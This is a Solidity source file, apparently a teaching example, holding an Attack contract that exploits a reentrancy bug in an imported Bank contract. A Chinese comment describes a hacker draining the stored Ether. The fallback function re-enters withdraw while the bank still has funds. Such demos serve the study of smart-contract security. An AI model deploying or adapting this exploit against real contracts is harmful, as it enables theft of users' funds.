// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

import "./Vulnerable.sol";

// 黑客尝试通过重入漏洞转出存储在Bank中的Ether

contract Attack {
    Bank bank;

    constructor(Bank _bank) {
        bank = _bank;
    }

    fallback() external payable {
        if (address(bank).balance >= 1 ether) {
            bank.withdraw(1 ether);
        }
    }

    function attack() public payable {
        bank.deposit{value: 1 ether}();
        bank.withdraw(1 ether);
    }

    function getBalance() public view returns(uint256) {
        return address(this).balance;
    }
}
